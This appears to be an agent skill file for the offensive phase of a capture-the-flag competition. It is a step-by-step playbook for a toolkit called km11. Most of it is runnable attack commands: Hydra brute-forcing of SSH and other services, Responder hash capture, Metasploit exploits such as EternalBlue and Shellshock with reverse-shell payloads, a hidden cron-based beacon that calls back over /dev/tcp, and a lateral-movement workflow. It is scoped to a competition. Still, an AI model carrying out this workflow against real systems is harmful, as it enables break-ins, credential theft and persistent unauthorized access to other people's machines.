# Skill: Scorched Earth — Offensive Operations

**Purpose:** Engage opponent infrastructure during the PvJ CTF offensive phase.
Credential attacks, exploitation, persistence, and flag harvesting.

> **CTF-authorized only.** These tools target opponent infrastructure, never
> our own boxes. Never use outside the CTF environment.

---

## Prerequisites

Install the offensive extras and external tools:

```bash
# Framework extras
pip install -e '.[all]'           # includes msgpack for Metasploit RPC

# External tools (on your analyst machine)
apt install hydra                 # brute-force
pip install Responder             # credential harvesting (or from git)

# Metasploit
msfconsole                        # verify installed
msfrpcd -P msf -S -f -a 127.0.0.1 -p 55553   # start RPC daemon
```

Check what's available:

```
km11> run credattack mode=check
```

## Phase 1: Credential Attacks

### Hydra brute-force

Target opponent SSH:

```
km11> run credattack target=10.1.0.5 mode=hydra service=ssh pass_list=/opt/wordlists/rockyou-mini.txt
# Cracked credentials are AUTO-STORED on the device:
#   cracked: [{login: root, password: toor}], stored: 1
# Other cartridges (beacon, flagharvest) will reuse them automatically.
```

Target other services:

```
km11> run credattack target=10.1.0.5 mode=hydra service=ftp pass_list=passwords.txt
km11> run credattack target=10.1.0.5 mode=hydra service=mysql user=root pass_list=passwords.txt
km11> run credattack target=10.1.0.5 mode=hydra service=http-get pass_list=passwords.txt
```

With a custom user list:

```
km11> run credattack target=10.1.0.5 mode=hydra service=ssh user_list=users.txt pass_list=passwords.txt
```

### Responder (credential harvesting)

Passive harvesting on the network — captures NTLMv2 hashes, HTTP basic auth,
etc. from opponent traffic:

```
km11> run credattack mode=responder interface=eth0 timeout=300
```

Responder runs for the specified timeout (default 120s). Timeout is normal
and expected — it means the capture window completed.

## Phase 2: Exploitation via Metasploit

### Setup

Start msfrpcd (must be running before using the exploit cartridge):

```bash
msfrpcd -P msf -S -f -a 127.0.0.1 -p 55553
```

Verify connectivity:

```python
# The exploit cartridge auto-connects. If msfrpcd is down:
km11> run exploit target=10.1.0.5 module=exploit/unix/ftp/vsftpd_234_backdoor payload=cmd/unix/interact
# Will report "msfrpcd unreachable" if not running
```

### Common CTF exploit modules

**FTP backdoor (vsFTPd 2.3.4):**

```
km11> run exploit target=10.1.0.5 module=exploit/unix/ftp/vsftpd_234_backdoor payload=cmd/unix/interact
```

**Samba usermap_script (CVE-2007-2447):**

```
km11> run exploit target=10.1.0.5 module=exploit/multi/samba/usermap_script payload=cmd/unix/reverse
```

**Shellshock (Apache mod_cgi):**

```
km11> run exploit target=10.1.0.5 module=exploit/linux/http/apache_mod_cgi_bash_env_exec payload=linux/x86/shell_reverse_tcp
```

**EternalBlue (MS17-010, Windows):**

```
km11> run exploit target=10.1.0.10 module=exploit/windows/smb/ms17_010_eternalblue payload=windows/x64/meterpreter/reverse_tcp
```

### Custom options

Pass additional Metasploit options via `opts`:

```
km11> run exploit target=10.1.0.5 module=exploit/multi/handler payload=linux/x86/meterpreter/reverse_tcp opts={"LHOST":"10.0.X.Y","LPORT":"4444"}
```

## Phase 3: Post-Exploitation Persistence

Once you have access to an opponent box, deploy a persistent callback.

### Reverse shell (calls back to your machine)

```
km11> run beacon target=10.1.0.5 type=reverse_shell callback_host=10.0.X.Y callback_port=4444
```

Listen for the callback:

```bash
nc -lvp 4444
# or for a more stable shell:
socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash
```

### Bind shell (listens on the target)

```
km11> run beacon target=10.1.0.5 type=bind_shell callback_port=5555
```

Connect to it:

```bash
nc 10.1.0.5 5555
```

### What the beacon does

1. Drops `/opt/.km11/beacon.sh` on the target
2. Installs a cron job (`* * * * *`) for persistence
3. Launches the shell immediately in the background
4. Uses fallback methods: bash `/dev/tcp`, then python socket

The beacon reconnects every 30 seconds if the connection drops.

## Phase 4: Flag Harvesting

### Search and collect

```
km11> run flagharvest target=10.1.0.5
```

Searches all paths in `[flags] search_paths` config:
- `/root/flag.txt`
- `/home/*/flag.txt`
- `/opt/flag.txt`
- `/var/flag.txt`

### With automatic scorebot submission

```
km11> run flagharvest target=10.1.0.5 submit_url=http://scorebot:8080/submit
```

Or configure it once in `kuangmark11.conf`:

```ini
[flags]
submit_url = http://scorebot:8080/submit
```

Then all future `flagharvest` runs auto-submit.

### Credential resolution

`flagharvest` uses the same credential resolution as all cartridges:
1. Per-device stored creds (auto-stored by Hydra, or manually via `creds add`)
2. Default credentials from config
3. Explicit override: `password=X` or `key_file=Y`

```
# Uses stored creds from Hydra automatically — no password needed
km11> run flagharvest target=10.1.0.5

# Or override explicitly
km11> run flagharvest target=10.1.0.5 user=admin password=cracked_pass
```

## Full Offensive Workflow

For each opponent box, execute this sequence:

```bash
# 1. Crack credentials (auto-stored on the device)
km11> run credattack target=10.1.0.5 mode=hydra service=ssh pass_list=passwords.txt

# 2. Harvest flags — uses cracked creds automatically
km11> run flagharvest target=10.1.0.5

# 3. Deploy persistent access
km11> run beacon target=10.1.0.5 type=reverse_shell callback_host=10.0.X.Y callback_port=4444

# 4. Try exploit modules for deeper access
km11> run exploit target=10.1.0.5 module=exploit/unix/ftp/vsftpd_234_backdoor payload=cmd/unix/interact

# 5. Re-harvest with elevated privileges
km11> run flagharvest target=10.1.0.5

# 6. Move laterally — repeat on next target
```

## Credential management for offense

All offensive cartridges share the same credential resolution:

```
explicit kwargs → per-device stored creds → config defaults
```

- **Hydra auto-stores:** Cracked credentials are parsed and saved on the
  Device entity. No manual step needed.
- **Check stored creds:** `creds list` shows all known credentials.
- **Manually add:** `creds add 10.1.0.5 admin password123` for creds
  obtained outside Hydra (e.g. from Metasploit sessions).
- **Beacon + flagharvest reuse:** After Hydra cracks a box, subsequent
  `beacon` and `flagharvest` runs against that box automatically use the
  cracked password — no `password=` argument needed.

## Operational notes

- **Hydra timeout:** Default 600s. If a service has account lockout, use a
  smaller password list or add `-t 4` to slow the rate.
- **Responder is passive.** It listens on the wire — no active scanning.
  Run it in the background during the entire offensive phase.
- **Beacon persistence:** The cron job runs every minute. If the opponent
  removes the script but not the cron entry, it'll error harmlessly. If they
  remove both, re-deploy.
- **Flag format:** Flags typically match `FLAG{...}` or similar CTF patterns.
  The flagharvest cartridge grabs any non-empty line from the flag paths.
- **msfrpcd auth:** Default user `msf`, password `msf`. Change in config
  `[exploit]` section if you use different credentials.

## Verification checklist

- [ ] `msfrpcd` is running and reachable (`exploit` cartridge connects)
- [ ] `hydra` is installed (`credattack mode=check`)
- [ ] `responder` is installed (`credattack mode=check`)
- [ ] `[beacon] callback_host` is set to your analyst machine IP
- [ ] `[flags] submit_url` is set (if auto-submitting)
- [ ] Test a reverse shell callback locally before the match
- [ ] Password lists are staged on the analyst machine
